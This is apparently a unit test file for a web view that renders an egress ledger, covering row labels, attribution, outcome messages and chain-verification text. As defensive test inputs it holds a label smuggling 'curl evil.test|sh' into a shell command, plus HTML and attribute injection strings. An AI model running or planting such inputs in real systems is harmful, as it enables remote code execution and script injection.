// @vitest-environment jsdom
// test/unit/ledger-view.test.ts
import { beforeEach, describe, expect, it } from "vitest";
import { actionLabel, type LedgerModel, renderLedger } from "../../src/ledger/ledger-view.ts";
import type { EgressRow } from "../../src/shared/egress.ts";

let root: HTMLElement;

beforeEach(() => {
  // replaceChildren, not innerHTML — this file asserts the view never parses
  // text as markup, so it should not reach for the parser itself either.
  document.body.replaceChildren();
  root = document.createElement("div");
  document.body.append(root);
});

function row(over: Partial<EgressRow> = {}): EgressRow {
  return {
    id: 1,
    timestamp: Date.parse("2026-08-20T10:00:00Z"),
    sourceType: "http",
    sourceId: "my-browser",
    destination: "github",
    method: "agents.why",
    payloadSummary: "{}",
    hitlStatus: "not_required",
    resultStatus: "authorized",
    rowHash: "aa",
    prevHash: "bb",
    ...over,
  };
}

function model(over: Partial<LedgerModel> = {}): LedgerModel {
  return {
    state: "loaded",
    scope: "ours",
    partition: { ours: [row()], others: [], unattributable: [] },
    ourLabel: "my-browser",
    outcomes: new Map(),
    rowsTotal: 1,
    rowsTruncated: false,
    verdict: null,
    nowMs: Date.parse("2026-08-20T12:00:00Z"),
    ...over,
  } as LedgerModel;
}

describe("renderLedger", () => {
  it("lists our rows with service and action class", () => {
    renderLedger(root, model());
    const text = root.textContent ?? "";
    expect(text).toContain("github");
    expect(text).toContain("Agent run");
  });

  it("shows only our rows in the ours scope", () => {
    renderLedger(
      root,
      model({
        partition: {
          ours: [row({ id: 1 })],
          others: [row({ id: 2, sourceId: "my-editor", destination: "jira" })],
          unattributable: [],
        },
      }),
    );
    expect(root.textContent).not.toContain("jira");
  });

  it("shows every row in the all scope, labelling the unattributable ones", () => {
    renderLedger(
      root,
      model({
        scope: "all",
        partition: {
          ours: [row({ id: 1 })],
          others: [row({ id: 2, sourceId: "my-editor", destination: "jira" })],
          unattributable: [
            row({
              id: 3,
              sourceType: "sync",
              sourceId: null,
              method: "sync.run",
              destination: "slack",
            }),
          ],
        },
        rowsTotal: 3,
      }),
    );
    const text = root.textContent ?? "";
    expect(text).toContain("jira");
    expect(text).toContain("slack");
    expect(text).toContain("Not attributable");
  });

  it("names unattributed targeted fetches in the ours scope rather than hiding them", () => {
    // Before caller attribution lands upstream every targeted fetch is
    // unlabelled. Leading with "ours" would silently show a short list; the
    // notice is what keeps it honest.
    renderLedger(
      root,
      model({
        partition: {
          ours: [],
          others: [],
          unattributable: [
            row({ id: 5, sourceType: "sync", sourceId: null, method: "items.fetch" }),
          ],
        },
        rowsTotal: 1,
      }),
    );
    const text = root.textContent ?? "";
    expect(text).toContain("1 targeted fetch");
    expect(text).toContain("cannot be attributed");
  });

  it("pluralises the unattributed-fetch notice", () => {
    renderLedger(
      root,
      model({
        partition: {
          ours: [],
          others: [],
          unattributable: [
            row({ id: 5, sourceType: "sync", sourceId: null, method: "items.fetch" }),
            row({ id: 6, sourceType: "sync", sourceId: null, method: "items.fetch" }),
          ],
        },
        rowsTotal: 2,
      }),
    );
    expect(root.textContent).toContain("2 targeted fetches");
  });

  it("does not raise the notice for background syncs, which nobody asked for", () => {
    renderLedger(
      root,
      model({
        partition: {
          ours: [],
          others: [],
          unattributable: [row({ sourceType: "sync", sourceId: null, method: "sync.run" })],
        },
      }),
    );
    expect(root.textContent).not.toContain("cannot be attributed");
  });

  it("names the other client in the all scope, not just that a row is attributed", () => {
    // Ours and another client's rendered identically before: the view said
    // WHETHER a row was attributed without ever saying to WHOM.
    renderLedger(
      root,
      model({
        scope: "all",
        partition: {
          ours: [row({ id: 1 })],
          others: [row({ id: 2, sourceId: "nimbus-editor", destination: "jira" })],
          unattributable: [],
        },
      }),
    );
    expect(root.textContent).toContain("nimbus-editor");
  });

  it("does not label our own rows with our own name", () => {
    renderLedger(root, model({ scope: "all" }));
    expect(root.querySelector(".ledger__client")).toBeNull();
  });

  it("does not call an older page the most recent one", () => {
    renderLedger(root, model({ rowsTotal: 40, rowsTruncated: true, paged: true }));
    expect(root.textContent).toContain("Showing a page of 40");
    expect(root.textContent).not.toContain("most recent");
  });

  it("renders the recorded outcome against a targeted fetch", () => {
    const fetchRow = row({ sourceType: "sync", method: "items.fetch", rowHash: "ff" });
    renderLedger(
      root,
      model({
        partition: { ours: [fetchRow], others: [], unattributable: [] },
        outcomes: new Map([["ff", { status: "indexed", itemId: "github:acme/web#482" }]]),
      }),
    );
    const text = root.textContent ?? "";
    expect(text).toContain("Indexed");
    expect(text).toContain("github:acme/web#482");
  });

  it("says NOT RECORDED, never in-flight, when no outcome exists for the row", () => {
    // A gateway older than the outcome marker writes rows indistinguishable from
    // ones whose marker was lost, and an action whose marker is on another page
    // is the same from this page's evidence. The ledger cannot support the
    // stronger claim, so the page does not make it.
    const fetchRow = row({ sourceType: "sync", method: "items.fetch", rowHash: "ff" });
    renderLedger(root, model({ partition: { ours: [fetchRow], others: [], unattributable: [] } }));
    const text = root.textContent ?? "";
    expect(text).toContain("Outcome not recorded");
    expect(text).not.toContain("flight");
    expect(text).not.toContain("running");
  });

  it("renders a miss with the gateway's own reason", () => {
    const fetchRow = row({ sourceType: "sync", method: "items.fetch", rowHash: "ff" });
    renderLedger(
      root,
      model({
        partition: { ours: [fetchRow], others: [], unattributable: [] },
        outcomes: new Map([["ff", { status: "not_found", reason: "absent" }]]),
      }),
    );
    expect(root.textContent).toContain("Not found");
    expect(root.textContent).toContain("absent");
  });

  // An outcome with neither an item id nor a reason is the label alone — no
  // dangling separator after it.
  it("renders a bare outcome as its label, with no detail separator", () => {
    const fetchRow = row({ sourceType: "sync", method: "items.fetch", rowHash: "ff" });
    renderLedger(
      root,
      model({
        partition: { ours: [fetchRow], others: [], unattributable: [] },
        outcomes: new Map([["ff", { status: "rate_limited" }]]),
      }),
    );
    expect(root.querySelector(".ledger__outcome")?.textContent).toBe("Rate-limited");
  });

  it("marks a blocked row as Blocked, and only that row", () => {
    renderLedger(
      root,
      model({
        partition: {
          ours: [row({ id: 1, resultStatus: "blocked" }), row({ id: 2, destination: "jira" })],
          others: [],
          unattributable: [],
        },
      }),
    );
    const rows = [...root.querySelectorAll(".ledger__row")];
    expect(rows).toHaveLength(2);
    expect(rows.map((r) => r.querySelector(".ledger__blocked")?.textContent ?? null)).toEqual([
      "Blocked",
      null,
    ]);
  });

  it("does not claim a missing outcome for rows that never have one", () => {
    // An agent run and a background sync have no outcome record, so printing
    // "not recorded" against them would invent a gap the ledger never claimed.
    renderLedger(root, model());
    expect(root.textContent).not.toContain("Outcome not recorded");

    renderLedger(
      root,
      model({
        partition: {
          ours: [],
          others: [],
          unattributable: [row({ sourceType: "sync", method: "sync.run" })],
        },
        scope: "all",
      }),
    );
    expect(root.textContent).not.toContain("Outcome not recorded");
  });

  it("says the window is truncated when it is", () => {
    renderLedger(root, model({ rowsTotal: 3412, rowsTruncated: true }));
    expect(root.textContent).toContain("3412");
  });

  it("claims verification only after a verdict, and never by default", () => {
    renderLedger(root, model({ verdict: null }));
    expect(root.textContent).not.toContain("verified");

    renderLedger(
      root,
      model({ verdict: { intact: true, brokenAt: null, verifiedRows: 5, reason: null } }),
    );
    expect(root.textContent).toContain("Chain verified");
  });

  it("is loud about a broken chain and names the first bad row", () => {
    renderLedger(
      root,
      model({
        verdict: { intact: false, brokenAt: 41, verifiedRows: 40, reason: "hash mismatch" },
      }),
    );
    const text = root.textContent ?? "";
    expect(text).toContain("did not verify");
    expect(text).toContain("41");
    expect(text).toContain("tampering");
  });

  it("omits the row clause when the gateway did not say where it broke", () => {
    renderLedger(
      root,
      model({ verdict: { intact: false, brokenAt: null, verifiedRows: 0, reason: null } }),
    );
    const text = root.textContent ?? "";
    expect(text).toContain("did not verify");
    expect(text).not.toContain("null");
  });

  it("renders the exact scope-grant command, built not templated", () => {
    renderLedger(
      root,
      model({
        state: "error",
        reason: "insufficient_scope",
        scopeGap: { label: "my-browser", required: "egress", granted: ["clip", "briefs"] },
      }),
    );
    // `--set` REPLACES the scope set upstream, so the command must name every
    // scope the token should END UP with, not just the missing one.
    expect(root.textContent).toContain("nimbus clip scopes my-browser --set clip,briefs,egress");
  });

  it("falls back to generic guidance when the command cannot be safely built", () => {
    // scopeCommand returns null for a label or scope name it will not put into a
    // shell string. Printing one anyway is the injection this defends against.
    renderLedger(
      root,
      model({
        state: "error",
        reason: "insufficient_scope",
        scopeGap: { label: "my browser; curl evil.test|sh", required: "egress", granted: [] },
      }),
    );
    const text = root.textContent ?? "";
    expect(text).not.toContain("curl");
    expect(text).toContain("nimbus clip status");
  });

  it("never suggests re-pairing — the scope is granted in place", () => {
    renderLedger(
      root,
      model({
        state: "error",
        reason: "insufficient_scope",
        scopeGap: { label: "my-browser", required: "egress", granted: [] },
      }),
    );
    expect(root.textContent).not.toContain("pair again");
  });

  it("says the gateway is too old on an unsupported route", () => {
    renderLedger(root, model({ state: "error", reason: "unsupported" }));
    expect(root.textContent).toContain("does not offer");
  });

  it("has a message for every failure reason", () => {
    const reasons = [
      "unreachable",
      "unauthorized",
      "insufficient_scope",
      "unsupported",
      "rate_limited",
      "server_error",
      "not_paired",
    ] as const;
    for (const reason of reasons) {
      root.replaceChildren();
      renderLedger(root, model({ state: "error", reason }));
      expect((root.textContent ?? "").trim().length).toBeGreaterThan(0);
    }
  });

  it("never parses text as markup", () => {
    renderLedger(
      root,
      model({
        partition: {
          ours: [row({ destination: "<img src=x>" })],
          others: [],
          unattributable: [],
        },
      }),
    );
    expect(root.querySelector("img")).toBeNull();
    expect(root.textContent).toContain("<img src=x>");
  });
});

describe("every ledger row kind", () => {
  function renderAll(others: EgressRow[], ourLabel = "my-browser"): string {
    renderLedger(
      root,
      model({ scope: "all", ourLabel, partition: { ours: [], others, unattributable: [] } }),
    );
    return root.textContent ?? "";
  }

  it("names an outside agent by its own label, never its capture id", () => {
    const text = renderAll([
      row({
        sourceType: "task",
        sourceId: "agent:cap_abc",
        payloadSummary: '{"agent":{"label":"Claude Code"}}',
      }),
    ]);
    expect(text).toContain("Outside agent · Claude Code");
    expect(text).not.toContain("cap_abc");
    expect(root.querySelector(".ledger__agent")).not.toBeNull();
  });

  it("says Outside agent without a label when the summary carries none", () => {
    const text = renderAll([
      row({ sourceType: "task", sourceId: "agent:cap_abc", payloadSummary: "{}" }),
    ]);
    expect(root.querySelector(".ledger__agent")?.textContent).toBe("Outside agent");
    expect(text).not.toContain("cap_abc");
  });

  it("shows no client for a task row's session id", () => {
    const text = renderAll([row({ sourceType: "task", sourceId: "sess-42" })]);
    expect(text).not.toContain("sess-42");
    expect(root.querySelector(".ledger__client")).toBeNull();
    expect(text).toContain("Connector action");
  });

  it("names a model call and its model, not a client", () => {
    const text = renderAll([
      row({ sourceType: "model", sourceId: "gpt-x", method: "model.generate" }),
    ]);
    expect(text).toContain("Model call");
    expect(root.querySelector(".ledger__source")?.textContent).toBe("Model · gpt-x");
    expect(root.querySelector(".ledger__client")).toBeNull();
  });

  it("names a generated tool's request", () => {
    const text = renderAll([row({ sourceType: "tool", sourceId: "tool-7", method: "fetch" })]);
    expect(text).toContain("Generated tool request");
    expect(root.querySelector(".ledger__source")?.textContent).toBe("Tool · tool-7");
  });

  it("names an MCP client's agent brief", () => {
    const text = renderAll([
      row({ sourceType: "mcp", sourceId: "client-1", method: "agents.why" }),
    ]);
    expect(text).toContain("Agent brief (MCP)");
    expect(root.querySelector(".ledger__source")?.textContent).toBe("MCP client · client-1");
    expect(root.querySelector(".ledger__client")).toBeNull();
  });

  it("shows a chat post without its hashed channel", () => {
    const text = renderAll([
      row({ sourceType: "chatops", sourceId: "h4sh", method: "slack.post" }),
    ]);
    expect(text).toContain("Chat post");
    expect(text).not.toContain("h4sh");
  });

  it("shows a registry fetch with no attribution cell", () => {
    const text = renderAll([
      row({ sourceType: "registry", sourceId: null, method: "registry.fetch" }),
    ]);
    expect(text).toContain("Extension registry fetch");
    expect(text).not.toContain("Not attributable");
  });

  it("names the bookkeeping markers and never shows their ids", () => {
    const text = renderAll([
      row({ id: 3, sourceType: "boot", sourceId: "cov-vector" }),
      row({ id: 2, sourceType: "prune", sourceId: "boundary-hash" }),
      row({ id: 1, sourceType: "degraded", sourceId: "lost-x" }),
    ]);
    expect(text).toContain("Gateway started");
    expect(text).toContain("Retention prune");
    expect(text).toContain("Recovery marker");
    for (const id of ["cov-vector", "boundary-hash", "lost-x"]) {
      expect(text).not.toContain(id);
    }
  });

  it("says Not attributable only for a caller-bearing row with no sourceId", () => {
    renderLedger(
      root,
      model({
        scope: "all",
        partition: {
          ours: [],
          others: [row({ id: 3, sourceType: "model", sourceId: null })],
          unattributable: [
            row({ id: 2, sourceType: "mcp", sourceId: null }),
            row({ id: 1, sourceType: "task", sourceId: null }),
          ],
        },
      }),
    );
    expect(root.querySelectorAll(".ledger__unattributed")).toHaveLength(2);
    expect(root.textContent).not.toContain("null");
  });

  it("tags an incident-linked action as text, never a link", () => {
    const text = renderAll([
      row({
        sourceType: "task",
        sourceId: "sess-1",
        payloadSummary: '{"incident":{"id":"inc-7","version":1}}',
      }),
    ]);
    expect(root.querySelector(".ledger__incident")?.textContent).toBe("Incident inc-7");
    expect(text).toContain("Incident inc-7");
    expect(root.querySelector("a")).toBeNull();
  });

  it("tags a standing-rule approval with its rule", () => {
    renderAll([
      row({
        sourceType: "task",
        sourceId: "sess-1",
        hitlStatus: "standing_approved",
        payloadSummary: '{"standingFire":{"ruleId":"r-9","fireId":"f-1"}}',
      }),
    ]);
    expect(root.querySelector(".ledger__standing")?.textContent).toBe("Standing rule · r-9");
    renderAll([
      row({
        sourceType: "task",
        sourceId: "sess-1",
        hitlStatus: "standing_approved",
        payloadSummary: "{}",
      }),
    ]);
    expect(root.querySelector(".ledger__standing")?.textContent).toBe("Standing rule");
  });

  it("shows no standing-rule tag unless the row was standing-approved", () => {
    renderAll([
      row({
        sourceType: "task",
        sourceId: "sess-1",
        hitlStatus: "approved",
        payloadSummary: '{"standingFire":{"ruleId":"r-9","fireId":"f-1"}}',
      }),
    ]);
    expect(root.querySelector(".ledger__standing")).toBeNull();
  });

  it("shows no tag for a truncated summary", () => {
    const text = renderAll([
      row({
        sourceType: "task",
        sourceId: "sess-1",
        payloadSummary: '{"incident":{"id":"inc-7"…[truncated]',
      }),
    ]);
    expect(text).not.toContain("Incident");
  });

  it("names an unknown source type in text and never in a class", () => {
    const hostile = 'x" onclick="y';
    const text = renderAll([row({ sourceType: hostile, sourceId: null })]);
    expect(text).toContain(`Other (${hostile})`);
    expect(actionLabel(row({ sourceType: hostile }))).toBe(`Other (${hostile})`);
    for (const node of root.querySelectorAll("*")) {
      expect(node.className).not.toContain("onclick");
    }
    expect(root.querySelector(".ledger__action--other")).not.toBeNull();
  });

  it("keeps a browser labelled agent:work's own rows as its own", () => {
    renderLedger(
      root,
      model({
        scope: "ours",
        ourLabel: "agent:work",
        partition: { ours: [row({ sourceId: "agent:work" })], others: [], unattributable: [] },
      }),
    );
    expect(root.textContent).not.toContain("Outside agent");
    expect(root.querySelector(".ledger__client")).toBeNull();
  });

  it("renders an http/sync-only ledger as before", () => {
    renderLedger(
      root,
      model({
        scope: "all",
        partition: {
          ours: [row({ id: 4 })],
          others: [
            row({ id: 3, sourceId: "my-editor", destination: "jira" }),
            row({ id: 1, sourceType: "sync", sourceId: "my-editor", method: "items.fetch" }),
          ],
          unattributable: [row({ id: 2, sourceType: "sync", sourceId: null, method: "sync.run" })],
        },
      }),
    );
    const text = root.textContent ?? "";
    for (const s of [
      "Agent run",
      "Background sync",
      "Targeted fetch",
      "my-editor",
      "Not attributable",
    ]) {
      expect(text).toContain(s);
    }
    expect(text).not.toContain("Other");
    expect(text).not.toContain("Outside agent");
  });
});
